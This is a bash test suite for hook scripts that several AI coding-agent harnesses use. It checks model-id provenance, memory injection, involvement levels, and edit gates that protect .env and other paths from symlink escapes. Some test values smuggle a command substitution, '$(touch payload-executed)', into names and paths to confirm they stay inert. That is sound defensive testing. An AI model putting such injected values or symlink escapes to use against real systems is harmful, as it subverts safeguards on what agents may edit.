#!/usr/bin/env bash
# Run the nine harnesses' hooks in a disposable project with Python and jq
# blocked: every payload is read and every reply written through
# .agents/scripts/json.sh alone. Payload text is data and is never executed.
set -euo pipefail
unset STAGE_REPOSITORY STAGE_HARNESSES DSH_SESSION_JSONL
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
p=stage
repo=$(cd "$(dirname "$0")/../../.." && pwd -P)
source "$repo/.agents/scripts/json.sh"
sandbox=$(mktemp -d "${TMPDIR:-/tmp}/${p}-hook-tests.XXXXXX")
sandbox=$(cd "$sandbox" && pwd -P)
trap 'rm -rf "$sandbox"' EXIT
project=$sandbox/project
mkdir -p "$project" "$sandbox/bin" "$sandbox/tmp" "$sandbox/kimi"
export PROBE_LOG=$sandbox/probe.log
for executable in python python3 jq perl; do
    cat > "$sandbox/bin/$executable" <<'BLOCK'
#!/bin/sh
printf '%s\n' "$0 $*" >> "$PROBE_LOG"
exit 97
BLOCK
    chmod +x "$sandbox/bin/$executable"
done
export PATH="$sandbox/bin:$PATH"
export TMPDIR=$sandbox/tmp
export KIMI_CODE_HOME=$sandbox/kimi
export CLAUDE_PROJECT_DIR=$project QWEN_PROJECT_DIR=$project DEVIN_PROJECT_DIR=$project
git -C "$project" init -q
mkdir -p "$project/.agents"
cp -R "$repo/.agents/scripts" "$project/.agents/"
hosts='claude codex qwen dsh cursor kimi-code pi agy devin'
hook_dir() {
    case "$1" in
        pi) printf '.pi/extensions/%s-hooks' "$p" ;;
        agy) printf '.agy/hooks' ;;
        *) printf '.%s/hooks' "$1" ;;
    esac
}
for host in $hosts; do
    directory=$(hook_dir "$host")
    mkdir -p "$project/$directory"
    cp "$repo/$directory/"*.sh "$project/$directory/"
done
cases=0 assertions=0 name=setup data=''
case_() { cases=$((cases + 1)); name=$*; }
fail() { printf 'FAIL %s: %s\n%s\n' "$name" "$*" "$data" >&2; exit 1; }
assert_equal() { assertions=$((assertions + 1)); [ "$data" = "$1" ] || fail "expected: $1"; }
assert_contains() { assertions=$((assertions + 1)); case "$data" in *"$1"*) ;; *) fail "missing: $1" ;; esac; }
assert_json() {
    local expression=$1
    shift
    assertions=$((assertions + 1))
    printf '%s\n' "$data" | "${p}_json_eval" "$expression" "$@" >/dev/null || fail "$expression"
}
hook_path() { hook=$project/$(hook_dir "$1")/${p}_$2.sh; }
run() {
    local expected=$1 input=$2 script=$3 status=0
    shift 3
    data=$(cd "$project" && printf '%s' "$input" | "$BASH" "$script" "$@" 2> "$sandbox/stderr") || status=$?
    assertions=$((assertions + 1))
    [ "$status" -eq "$expected" ] || fail "exit $status, expected $expected: $(cat "$sandbox/stderr")"
}
write() { mkdir -p "$(dirname "$project/$1")"; printf '%s\n' "$2" > "$project/$1"; }
tool_input() { "${p}_json_new" 'r=object(); x=object(); put(x,a(1),string(a(2))); put(r,"tool_input",x); print json(r)' "$@"; }
agy_call() { "${p}_json_new" 'r=object(); tc=object(); args=object(); put(args,a(1),string(a(2))); put(tc,"args",args); put(r,"toolCall",tc); print json(r)' "$@"; }

# Model ids: each harness reads its own transcript shape.
write claude.jsonl '{"type":"assistant","message":{"model":"claude-old"}}
{"type":"assistant","message":{"model":"claude-current"}}
{"type":"assistant","isSidechain":true,"message":{"model":"delegate-other"}}
{"type":"assistant","message":{"model":"<synthetic>"}}'
hook_path claude model_id
case_ 'Claude live transcript wins over stale session model'
run 0 '' "$hook" --resolve "$project/claude.jsonl" claude-old
assert_equal claude-current
case_ 'Claude unreadable transcript uses exact session fallback'
run 0 '' "$hook" --resolve "$project/absent" 'claude-fallback[1m]'
assert_equal 'claude-fallback[1m]'
model_literal='model "quoted" \ $(touch payload-executed)'
transcript_literal="$project/trace \"quoted\" \\ \$(touch payload-executed).jsonl"
for host in claude codex qwen dsh; do
    hook_path "$host" model_id
    case_ "$host payload extraction and JSON encoding"
    payload=$("${p}_json_object" model "$model_literal" transcript_path "$transcript_literal")
    run 0 "$payload" "$hook"
    assert_json 'if(!(equal(at(r,".hookSpecificOutput.hookEventName"),parse("\"SessionStart\"")) && (type(at(r,".hookSpecificOutput.additionalContext"))=="string"))) exit 1'
    case_ "$host absent model and transcript remain unrecorded"
    run 0 '{}' "$hook"
    assert_json 'if(!index(val(at(r,".hookSpecificOutput.additionalContext")),"unrecorded")) exit 1'
done
write codex.jsonl '{"type":"turn_context","payload":{"model":"gpt-old"}}
{"type":"assistant","message":{"model":"ignored"}}
{"type":"turn_context","payload":{"model":"gpt-current"}}'
hook_path codex model_id
case_ 'Codex live turn_context overrides stale session model'
run 0 '' "$hook" --resolve "$project/codex.jsonl" gpt-old
assert_equal gpt-current
case_ 'Codex --resolve ignores auto fallback when rollout is unreadable'
run 0 '' "$hook" --resolve "$project/absent" auto
assert_equal ''
case_ 'Codex --resolve recovers concrete model when session started as auto'
run 0 '' "$hook" --resolve "$project/codex.jsonl" auto
assert_equal gpt-current
case_ 'Codex SessionStart separates model_arg from punctuation with em-dash and guards auto'
payload=$("${p}_json_object" model gpt-5.6-sol transcript_path "$project/codex.jsonl")
run 0 "$payload" "$hook"
assert_json 'if(index(val(at(r,".hookSpecificOutput.additionalContext")),"codex.jsonl gpt-5.6-sol.") || index(val(at(r,".hookSpecificOutput.additionalContext")),"codex.jsonl gpt-5.6-sol,")) exit 1'
assert_json 'if(!index(val(at(r,".hookSpecificOutput.additionalContext")),"codex.jsonl gpt-5.6-sol — then") || !index(val(at(r,".hookSpecificOutput.additionalContext")),"codex.jsonl gpt-5.6-sol — replacing")) exit 1'
payload=$("${p}_json_object" model auto transcript_path "$project/codex.jsonl")
run 0 "$payload" "$hook"
assert_json 'if(index(val(at(r,".hookSpecificOutput.additionalContext")),"session_model_id = auto")) exit 1'
assert_json 'if(!index(val(at(r,".hookSpecificOutput.additionalContext")),"session_model_id = unrecorded")) exit 1'
write codex-auto-artifact.md '---
model_id: unrecorded
---'
case_ 'Codex --check expects unrecorded when rollout is absent and session model is auto'
run 0 '' "$hook" --check "$project/codex-auto-artifact.md" "$project/absent" auto
write qwen.jsonl '{"type":"assistant","model":"qwen-old"}
{"type":"user","model":"ignored"}
{"type":"assistant","model":"qwen-current"}'
hook_path qwen model_id
case_ 'Qwen uses last assistant model'
run 0 '' "$hook" --resolve "$project/qwen.jsonl" qwen-start
assert_equal qwen-current
case_ 'Qwen --resolve ignores auto fallback when transcript is unreadable'
run 0 '' "$hook" --resolve "$project/absent" auto
assert_equal ''
case_ 'Qwen --resolve recovers concrete model when session started as auto'
run 0 '' "$hook" --resolve "$project/qwen.jsonl" auto
assert_equal qwen-current
case_ 'Qwen SessionStart with auto model omits auto and falls back to unrecorded without transcript'
run 0 '{"model":"auto"}' "$hook"
assert_json 'if(!index(val(at(r,".hookSpecificOutput.additionalContext")),"unrecorded")) exit 1'
assert_json 'if(index(val(at(r,".hookSpecificOutput.additionalContext")),"is auto")) exit 1'
write dsh.jsonl '{"type":"request/context","data":{"provider":"old","model":"old"}}
packed non-json chunk
{"type":"request/header","data":{"header":{"config":{"provider":"deepseek","model":"deepseek-new"}}}}
partial tail'
hook_path dsh model_id
case_ 'DSH last route handles header shape and invalid lines'
run 0 '' "$hook" --resolve "$project/dsh.jsonl"
assert_equal deepseek/deepseek-new
hook_path cursor model_id
case_ 'Cursor model_id takes precedence and is JSON-encoded'
run 0 '{"model_id":"cursor \"exact\"","model":"cursor-generic"}' "$hook"
assert_json 'if(!index(val(at(r,".additional_context")),"cursor \"exact\"") || index(val(at(r,".additional_context")),"cursor-generic")) exit 1'
case_ 'Cursor missing model remains unrecorded'
run 0 '{}' "$hook"
assert_json 'if(!index(val(at(r,".additional_context")),"unrecorded")) exit 1'
printf '%s\n' 'default_model = "kimi-test-model" # fixture' > "$KIMI_CODE_HOME/config.toml"
hook_path kimi-code model_id
case_ 'Kimi configured model injects plain provenance'
run 0 '{"session_id":"model-session"}' "$hook"
assert_contains kimi-test-model
case_ 'Kimi model injection deduplicates the session'
run 0 '{"session_id":"model-session"}' "$hook"
assert_equal ''
printf '%s\n' "default_model = 'kimi-single' # single-quoted fixture" > "$KIMI_CODE_HOME/config.toml"
case_ 'Kimi handles single-quoted TOML model and slashes in session_id'
run 0 '{"session_id":"nested/model-session"}' "$hook"
assert_contains kimi-single
case_ 'Kimi deduplicates session_id containing slashes'
run 0 '{"session_id":"nested/model-session"}' "$hook"
assert_equal ''
printf '[providers.other]\ndefault_model = "wrong-subtable-model"\n' > "$KIMI_CODE_HOME/config.toml"
case_ 'Kimi ignores default_model inside a TOML [subtable]'
run 0 '{"session_id":"subtable-only-session"}' "$hook"
assert_contains unrecorded
assertions=$((assertions + 1))
case "$data" in *wrong-subtable-model*) fail 'leaked subtable default_model' ;; esac
printf 'default_model = ""\n[providers.other]\ndefault_model = "wrong-subtable-model"\n' > "$KIMI_CODE_HOME/config.toml"
case_ 'Kimi ignores empty top-level default_model and does not fall into subtable'
run 0 '{"session_id":"empty-top-session"}' "$hook"
assert_contains unrecorded
printf 'default_model = "kimi-top-level"\n[providers.other]\ndefault_model = "wrong-subtable-model"\n' > "$KIMI_CODE_HOME/config.toml"
case_ 'Kimi reads non-empty top-level default_model before [subtable]'
run 0 '{"session_id":"top-before-sub-session"}' "$hook"
assert_contains kimi-top-level
assertions=$((assertions + 1))
case "$data" in *wrong-subtable-model*) fail 'leaked subtable default_model' ;; esac
hook_path pi model_id
case_ 'Pi preserves runtime model text'
run 0 '' "$hook" "$model_literal"
assert_contains "$model_literal"
hook_path agy model_id
write agy.jsonl '{"step_index":0,"type":"USER_INPUT","content":"hi"}
{"step_index":1,"type":"PLANNER_RESPONSE","model":"gemini-4-old"}
{"step_index":2,"type":"PLANNER_RESPONSE","model":"gemini-4-live"}
{"step_index":3,"type":"PLANNER_RESPONSE","model":"auto"}'
case_ 'Antigravity --resolve reads the latest concrete PLANNER_RESPONSE model'
run 0 '' "$hook" --resolve "$project/agy.jsonl" gemini-4-old
assert_equal gemini-4-live
case_ 'Antigravity --resolve recovers concrete model when session started as auto'
run 0 '' "$hook" --resolve "$project/agy.jsonl" auto
assert_equal gemini-4-live
case_ 'Antigravity --resolve falls back to concrete session model when transcript is unreadable'
run 0 '' "$hook" --resolve "$project/absent" gemini-4-fallback
assert_equal gemini-4-fallback
case_ 'Antigravity --resolve stays empty for auto fallback when transcript is unreadable'
run 0 '' "$hook" --resolve "$project/absent" auto
assert_equal ''
case_ 'Antigravity SessionStart with transcriptPath injects shell-quoted --resolve command'
payload=$("${p}_json_object" modelName "$model_literal" transcriptPath "$transcript_literal")
run 0 "$payload" "$hook"
printf -v quoted_transcript '%q' "$transcript_literal"
printf -v quoted_model '%q' "$model_literal"
assert_json 'if(!index(val(at(r,".injectSteps[0].systemMessage.systemMessage")),a(1) " " a(2))) exit 1' "$quoted_transcript" "$quoted_model"
case_ 'Antigravity SessionStart with auto modelName and transcriptPath still injects --resolve'
payload=$("${p}_json_object" modelName auto transcriptPath "$project/agy.jsonl")
run 0 "$payload" "$hook"
assert_json 'if(!index(val(at(r,".injectSteps[0].systemMessage.systemMessage")),"--resolve")) exit 1; if(index(val(at(r,".injectSteps[0].systemMessage.systemMessage"))," auto ")) exit 1'
case_ 'Antigravity injects a concrete modelName via injectSteps when no transcriptPath'
run 0 '{"modelName":"gemini-4-hydrogen"}' "$hook"
assert_json 'if(!index(val(at(r,".injectSteps[0].systemMessage.systemMessage")),"gemini-4-hydrogen")) exit 1'
case_ 'Antigravity treats auto modelName without transcriptPath as unrecorded'
run 0 '{"modelName":"auto"}' "$hook"
assert_json 'if(!index(val(at(r,".injectSteps[0].systemMessage.systemMessage")),"unrecorded")) exit 1'
hook_path devin model_id
case_ 'Devin SessionStart without model stays unrecorded'
run 0 '{"source":"startup","session_id":"devin-s1"}' "$hook"
assert_json 'if(!(equal(at(r,".hookSpecificOutput.hookEventName"),parse("\"SessionStart\"")) && index(val(at(r,".hookSpecificOutput.additionalContext")),"unrecorded"))) exit 1'

# Memory: every copy derives the project root from its own path.
for host in $hosts; do
    hook_path "$host" memory
    case_ "$host empty memory is silent"
    run 0 '{}' "$hook"
    assert_equal ''
done
summary='Use "quoted" paths and \ separators; $(touch payload-executed) stays text.'
write ".$p/memory/new.md" "---
type: decision
scope: project
verified: 2099-01-01
summary: $summary
---
Owned body."
write ".$p/memory/old.md" '---
type: env
scope: machine:test
verified: 2000-01-01
summary: Old environment
---'
write ".$p/memory/fresh-env.md" '---
type: env
scope: machine:test
verified: 2099-01-01
summary: Fresh environment
---'
write ".$p/memory/local/local.md" '---
type: pitfall
scope: machine:test
verified: 2098-01-01
---
Fallback body sentence.'
printf -- '---\r\ntype: env\r\nscope: machine:win\r\nverified: 2099-01-02\r\nsummary: CRLF memory entry\r\n---\r\nBody.\r\n' > "$project/.$p/memory/crlf.md"
index=''
for host in $hosts; do
    hook_path "$host" memory
    case_ "$host lists shared and local memory with stale flags and CRLF support"
    run 0 '' "$hook" --list
    assert_contains "Shared (.$p/memory/):"
    assert_contains "Machine-local (.$p/memory/local/):"
    assert_contains "$summary"
    assert_contains 'Fresh environment'
    assert_contains 'CRLF memory entry'
    assert_contains 'Fallback body sentence.'
    assert_contains '[stale: verify before relying on it]'
    assertions=$((assertions + 1))
    [ "$(printf '%s\n' "$data" | grep -c '\[stale:')" -eq 1 ] || fail 'expected exactly 1 stale memory (fresh env must not be marked stale)'
    assertions=$((assertions + 1))
    case "$data" in *$'\r'*) fail 'CRLF memory leaked CR byte into output' ;; esac
    if [ -z "$index" ]; then index=$data; else assert_equal "$index"; fi
    case_ "$host injects memory in its native output format"
    run 0 '{"session_id":"memory-session"}' "$hook"
    case "$host" in
        cursor) assert_json 'if(!index(val(at(r,".additional_context")),a(1))) exit 1' "$summary" ;;
        agy) assert_json 'if(!index(val(at(r,".injectSteps[0].systemMessage.systemMessage")),a(1))) exit 1' "$summary" ;;
        kimi-code|pi) assert_contains "$summary" ;;
        *) assert_json 'if(!(equal(at(r,".hookSpecificOutput.hookEventName"),parse("\"SessionStart\"")))) exit 1; if(!index(val(at(r,".hookSpecificOutput.additionalContext")),a(1))) exit 1' "$summary" ;;
    esac
done

# Involve level: the typed command's token, never discussion or a sidechain.
cat > "$sandbox/level.sh" <<LEVEL
#!/usr/bin/env bash
. "\$1"
${p}_involve_level "\$2" "\$3"
LEVEL
write .env 'INVOLVE=high'
level_helper=$project/.claude/hooks/${p}_involve_level.sh
level_payload=$("${p}_json_object" transcript_path "$project/involve.jsonl")
case_ 'Involve defaults to project environment'
run 0 '' "$sandbox/level.sh" "$level_helper" '{}' "$project"
assert_equal high
write involve.jsonl "{\"type\":\"user\",\"message\":{\"content\":\"<command-name>/$p-auto</command-name><command-args>goal involve=low</command-args>\"}}
{\"type\":\"user\",\"message\":{\"content\":\"Discussion about involve=high\"}}
{\"type\":\"user\",\"isSidechain\":true,\"message\":{\"content\":\"<command-name>/$p-auto</command-name><command-args>goal involve=high</command-args>\"}}"
case_ 'Involve uses the typed token and ignores discussion and sidechain'
run 0 '' "$sandbox/level.sh" "$level_helper" "$level_payload" "$project"
assert_equal low
printf '%s\n' "{\"type\":\"assistant\",\"message\":{\"content\":[{\"type\":\"tool_use\",\"name\":\"Skill\",\"input\":{\"skill\":\"$p-flow-status\",\"args\":\"\"}}]}}" >> "$project/involve.jsonl"
case_ 'Involve tokenless Skill does not reset the user level'
run 0 '' "$sandbox/level.sh" "$level_helper" "$level_payload" "$project"
assert_equal low
printf '%s\n' "{\"type\":\"assistant\",\"message\":{\"content\":[{\"type\":\"tool_use\",\"name\":\"Skill\",\"input\":{\"skill\":\"$p-flow-status\",\"args\":\"x involve=medium\"}}]}}" >> "$project/involve.jsonl"
case_ 'Involve follows a forwarded Skill token (escalating low -> medium)'
run 0 '' "$sandbox/level.sh" "$level_helper" "$level_payload" "$project"
assert_equal medium
printf '%s\n' "{\"type\":\"assistant\",\"message\":{\"content\":[{\"type\":\"tool_use\",\"name\":\"Skill\",\"input\":{\"skill\":\"$p-flow-status\",\"args\":\"x involve=low\"}}]}}" >> "$project/involve.jsonl"
case_ 'Involve Skill token only escalates and cannot lower typed high to low'
write involve-escalate.jsonl "{\"type\":\"user\",\"message\":{\"content\":\"<command-name>/$p-auto</command-name><command-args>goal involve=high</command-args>\"}}
{\"type\":\"assistant\",\"message\":{\"content\":[{\"type\":\"tool_use\",\"name\":\"Skill\",\"input\":{\"skill\":\"$p-sect-drafter\",\"args\":\"01 involve=low\"}}]}}"
escalate_payload=$("${p}_json_object" transcript_path "$project/involve-escalate.jsonl")
run 0 '' "$sandbox/level.sh" "$level_helper" "$escalate_payload" "$project"
assert_equal high
printf '%s\n' "{\"type\":\"user\",\"message\":{\"content\":\"<command-name>/$p-flow-status</command-name>\"}}" >> "$project/involve.jsonl"
case_ 'Involve next typed command without a token restores the environment'
run 0 '' "$sandbox/level.sh" "$level_helper" "$level_payload" "$project"
assert_equal high

# Devin UserPromptSubmit recorder persists per-session involve= token (0600) and
# both Devin edit and bash gates honor it over .env.
write .env 'INVOLVE=high'
hook_path devin involve_record
case_ 'Devin UserPromptSubmit records /stage-auto involve=low for session'
run 0 "$("${p}_json_object" prompt "/$p-auto draft 01 involve=low" session_id devin-rec-1)" "$hook"
hook_path devin involve_gate
case_ 'Devin edit gate honors recorded involve=low over INVOLVE=high in .env'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$project/src/example.sh" devin-rec-1)" "$hook"
assert_json 'if(!equal(at(r,".decision"),parse("\"approve\""))) exit 1'
hook_path devin bash_gate
case_ 'Devin bash gate honors recorded involve=low over INVOLVE=high in .env'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' 'rg --files src' devin-rec-1)" "$hook"
assert_json 'if(!equal(at(r,".decision"),parse("\"approve\""))) exit 1'
hook_path devin involve_record
case_ 'Devin UserPromptSubmit bare /stage command clears session override back to .env'
run 0 "$("${p}_json_object" prompt "/$p-flow-status" session_id devin-rec-1)" "$hook"
hook_path devin involve_gate
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$project/src/example.sh" devin-rec-1)" "$hook"
assert_equal ''

# Multi-agent /swarm, /teamwork, and single-wrapper involve= resolution across
# Devin, Claude, Codex, Qwen, and Antigravity (including reset, stop= boundary,
# ignored non-command prose, and protected paths mates/ / template/ / .env).
write .env 'INVOLVE=high'
for prompt_case in \
    '/swarm draft 01 involve=low' \
    '/teamwork audit claims involve=low' \
    "/swarm /$p-auto draft 01 involve=low" \
    "/goal /$p-auto draft 01 involve=low" \
    '/swarm draft 01 involve=low stop=done trailing'; do
    hook_path devin involve_record
    case_ "Devin UserPromptSubmit records $prompt_case as low"
    run 0 "$("${p}_json_object" prompt "$prompt_case" session_id devin-swarm-1)" "$hook"
    hook_path devin involve_gate
    run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$project/src/example.sh" devin-swarm-1)" "$hook"
    assert_json 'if(!equal(at(r,".decision"),parse("\"approve\""))) exit 1'
    for prot in "$project/mates/MANIFEST.md" "$project/cycls/x_2026/template/k.cls" "$project/.env"; do
        case_ "Devin edit gate still blocks $prot under $prompt_case"
        run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$prot" devin-swarm-1)" "$hook"
        assert_equal ''
    done
    hook_path devin involve_record
    case_ "Devin UserPromptSubmit bare /swarm resets session override back to .env after $prompt_case"
    run 0 "$("${p}_json_object" prompt '/swarm new task without token' session_id devin-swarm-1)" "$hook"
    hook_path devin involve_gate
    run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$project/src/example.sh" devin-swarm-1)" "$hook"
    assert_equal ''
done
for ignored_case in \
    'please use swarm involve=low' \
    'please use /swarm involve=low' \
    '/swarming draft 01 involve=low' \
    '/swarm draft 01 stop=done involve=low trailing' \
    '/swarm draft 01 stop=involve=low'; do
    hook_path devin involve_record
    case_ "Devin UserPromptSubmit does not grant low for: $ignored_case"
    run 0 "$("${p}_json_object" prompt "$ignored_case" session_id devin-swarm-2)" "$hook"
    hook_path devin involve_gate
    run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"session_id",string(a(2))); print json(r)' "$project/src/example.sh" devin-swarm-2)" "$hook"
    assert_equal ''
done

write claude-swarm.jsonl '{"type":"user","message":{"content":"<command-name>/swarm</command-name><command-args>draft 01 involve=low</command-args>"}}'
case_ 'Claude involve level resolves /swarm involve=low'
run 0 '' "$sandbox/level.sh" "$level_helper" "$("${p}_json_object" transcript_path "$project/claude-swarm.jsonl")" "$project"
assert_equal low
write claude-teamwork.jsonl '{"type":"user","message":{"content":"<command-name>/teamwork</command-name><command-args>audit involve=low</command-args>"}}'
case_ 'Claude involve level resolves /teamwork involve=low'
run 0 '' "$sandbox/level.sh" "$level_helper" "$("${p}_json_object" transcript_path "$project/claude-teamwork.jsonl")" "$project"
assert_equal low
write claude-wrapped.jsonl "{\"type\":\"user\",\"message\":{\"content\":\"<command-name>/goal</command-name><command-args>/$p-auto draft 01 involve=low</command-args>\"}}"
case_ 'Claude involve level resolves /goal /stage-auto involve=low'
run 0 '' "$sandbox/level.sh" "$level_helper" "$("${p}_json_object" transcript_path "$project/claude-wrapped.jsonl")" "$project"
assert_equal low
printf '%s\n' '{"type":"user","message":{"content":"<command-name>/swarm</command-name><command-args>new goal</command-args>"}}' >> "$project/claude-swarm.jsonl"
case_ 'Claude involve level resets to .env on subsequent /swarm without involve='
run 0 '' "$sandbox/level.sh" "$level_helper" "$("${p}_json_object" transcript_path "$project/claude-swarm.jsonl")" "$project"
assert_equal high
write claude-stop.jsonl '{"type":"user","message":{"content":"<command-name>/swarm</command-name><command-args>draft 01 stop=done involve=low trailing</command-args>"}}'
case_ 'Claude involve level respects stop= boundary on /swarm'
run 0 '' "$sandbox/level.sh" "$level_helper" "$("${p}_json_object" transcript_path "$project/claude-stop.jsonl")" "$project"
assert_equal high

# 4-harness transcript involve resolution: Codex and Qwen honor per-invocation involve=low.
write .env 'INVOLVE=high'
write codex-involve.jsonl "{\"type\":\"event_msg\",\"payload\":{\"type\":\"user_message\",\"message\":\"\$$p-auto draft 01 involve=low\"}}"
hook_path codex involve_gate
case_ 'Codex edit gate honors per-invocation involve=low from transcript_path'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' '*** Begin Patch
*** Update File: src/example.sh
*** End Patch' "$project/codex-involve.jsonl")" "$hook"
assert_json 'if(!equal(at(r,".hookSpecificOutput.decision.behavior"),parse("\"allow\""))) exit 1'
write codex-swarm.jsonl '{"type":"event_msg","payload":{"type":"user_message","message":"/swarm draft 01 involve=low"}}'
case_ 'Codex edit gate honors /swarm involve=low and blocks mates/'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' '*** Begin Patch
*** Update File: src/example.sh
*** End Patch' "$project/codex-swarm.jsonl")" "$hook"
assert_json 'if(!equal(at(r,".hookSpecificOutput.decision.behavior"),parse("\"allow\""))) exit 1'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' '*** Begin Patch
*** Update File: mates/MANIFEST.md
*** End Patch' "$project/codex-swarm.jsonl")" "$hook"
assert_equal ''
printf '%s\n' '{"type":"event_msg","payload":{"type":"user_message","message":"/teamwork next task"}}' >> "$project/codex-swarm.jsonl"
case_ 'Codex edit gate resets to .env after /teamwork without involve='
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' '*** Begin Patch
*** Update File: src/example.sh
*** End Patch' "$project/codex-swarm.jsonl")" "$hook"
assert_equal ''
write qwen-involve.jsonl "{\"type\":\"user\",\"message\":{\"parts\":[{\"text\":\"/$p-sect-drafter 01 involve=low\"}]}}"
hook_path qwen involve_gate
case_ 'Qwen edit gate honors per-invocation involve=low from transcript_path'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' "$project/src/example.sh" "$project/qwen-involve.jsonl")" "$hook"
assert_json 'if(!equal(at(r,".hookSpecificOutput.permissionDecision"),parse("\"allow\""))) exit 1'
write qwen-swarm.jsonl '{"type":"user","message":{"parts":[{"text":"/teamwork draft 01 involve=low"}]}}'
case_ 'Qwen edit gate honors /teamwork involve=low and blocks mates/'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' "$project/src/example.sh" "$project/qwen-swarm.jsonl")" "$hook"
assert_json 'if(!equal(at(r,".hookSpecificOutput.permissionDecision"),parse("\"allow\""))) exit 1'
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' "$project/mates/MANIFEST.md" "$project/qwen-swarm.jsonl")" "$hook"
assert_equal ''
printf '%s\n' '{"type":"user","message":{"parts":[{"text":"/swarm next task"}]}}' >> "$project/qwen-swarm.jsonl"
case_ 'Qwen edit gate resets to .env after /swarm without involve='
run 0 "$("${p}_json_new" 'r=object(); x=object(); put(x,"file_path",string(a(1))); put(r,"tool_input",x); put(r,"transcript_path",string(a(2))); print json(r)' "$project/src/example.sh" "$project/qwen-swarm.jsonl")" "$hook"
assert_equal ''

# Internal symlink escapes: dir symlink to outside, file symlink to .env/mates, broken symlink, symlink loop.
write .env 'INVOLVE=low'
mkdir -p "$sandbox/outside-dir" "$project/mates" "$project/sub"
ln -s "$sandbox/outside-dir" "$project/link_out"
ln -s "$project/.env" "$project/link_env"
ln -s "$project/mates/MANIFEST.md" "$project/link_mates"
ln -s "$sandbox/nonexistent-out" "$project/link_broken"
ln -s "$project/link_loop_b" "$project/link_loop_a"
ln -s "$project/link_loop_a" "$project/link_loop_b"
for host in claude qwen devin agy codex; do
    hook_path "$host" involve_gate
    for bad_link in "$project/link_out/secret.txt" "$project/link_out/new/deep.txt" \
        "$project/link_env" "$project/link_mates" "$project/link_broken" "$project/link_loop_a"; do
        case_ "$host edit gate blocks internal symlink escape $bad_link"
        case "$host" in
            agy) run 0 "$(agy_call Path "$bad_link")" "$hook" ;;
            codex) run 0 "$(tool_input command "*** Begin Patch
*** Update File: $bad_link
*** End Patch")" "$hook" ;;
            *) run 0 "$(tool_input file_path "$bad_link")" "$hook" ;;
        esac
        assert_equal ''
    done
done
hook_path codex involve_gate
case_ 'Codex edit gate blocks relative patch when cwd is an escaping symlink inside root'
data=$(cd "$project" && printf '%s' "$("${p}_json_new" 'r=object(); x=object(); put(x,"command",string(a(1))); put(r,"tool_input",x); put(r,"cwd",string(a(2))); print json(r)' '*** Begin Patch
*** Update File: secret.txt
*** End Patch' "$project/link_out")" | "$BASH" "$hook" 2>"$sandbox/stderr")
assert_equal ''
rm -f "$project/link_out" "$project/link_env" "$project/link_mates" "$project/link_broken" "$project/link_loop_a" "$project/link_loop_b"

# Edit gates allow ordinary project files at low involvement only.
write .env 'INVOLVE=low'
for host in claude qwen devin agy; do
    hook_path "$host" involve_gate
    for edited in "$project/src/quoted file.txt" "$project/.env" "$project/.ENV" "$project/src/../outside" \
        "$project/mates" "$project/Mates" "$project/mates/x.csv" "$project/Mates/MANIFEST.md" \
        "$project/cycls/x_2026/template" "$project/cycls/x_2026/poster/template" \
        "$project/CYCLS/x_2026/Poster/Template/p.cls" "$sandbox/outside"; do
        if [ "$host" = agy ]; then payload=$(agy_call TargetFile "$edited"); else payload=$(tool_input file_path "$edited"); fi
        if [ "$edited" = "$project/src/quoted file.txt" ]; then
            case_ "$host edit gate allows an ordinary project file"
            run 0 "$payload" "$hook"
            case "$host" in
                agy) assert_json 'if(!equal(at(r,".decision"),parse("\"auto_approve\""))) exit 1' ;;
                devin) assert_json 'if(!equal(at(r,".decision"),parse("\"approve\""))) exit 1' ;;
                *) assert_json 'if(!equal(at(r,".hookSpecificOutput.permissionDecision"),parse("\"allow\""))) exit 1' ;;
            esac
        else
            case_ "$host edit gate leaves $edited undecided"
            run 0 "$payload" "$hook"
            assert_equal ''
        fi
    done
done
# Symlinked project root: all five edit gates accept logical and physical paths
# alike, and still block protected paths through the logical symlink.
project_link=$sandbox/project-link
ln -s "$project" "$project_link"
for host in claude qwen devin agy codex; do
    case "$host" in
        agy) hook=$project_link/.agy/hooks/${p}_involve_gate.sh ;;
        codex) hook=$project_link/.codex/hooks/${p}_involve_gate.sh ;;
        *) hook_path "$host" involve_gate ;;
    esac
    case_ "$host edit gate allows ordinary file via logical symlink root"
    case "$host" in
        agy)
            payload=$(agy_call Path "$project_link/src/example.sh")
            run 0 "$payload" "$hook"
            assert_json 'if(!equal(at(r,".decision"),parse("\"auto_approve\""))) exit 1' ;;
        codex)
            payload=$(tool_input command "*** Begin Patch
*** Update File: $project_link/src/example.sh
*** End Patch")
            run 0 "$payload" "$hook"
